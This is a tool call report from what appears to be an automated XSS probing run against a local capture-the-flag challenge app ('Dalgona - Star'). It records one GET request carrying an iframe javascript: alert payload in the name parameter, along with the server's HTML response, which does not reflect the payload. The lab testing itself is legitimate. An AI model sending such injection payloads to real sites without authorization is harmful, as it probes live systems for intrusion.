# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: probe_iframe_js_protocol
- **Call ID**: 3IdSuPkafpAOzuLWEhCoGTPnBa7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<iframe src=javascript:alert('XSS')></iframe>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32785/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/page)
[info] request packet (247 bytes):
GET /page?name=%3Ciframe+src%3Djavascript%3Aalert%28%27XSS%27%29%3E%3C%2Fiframe%3E HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32785 is open
[info] dns: 754ns, connect: 408.718µs, server: 189.487565ms, total: 191.149369ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-683303215.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 12:32:55 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
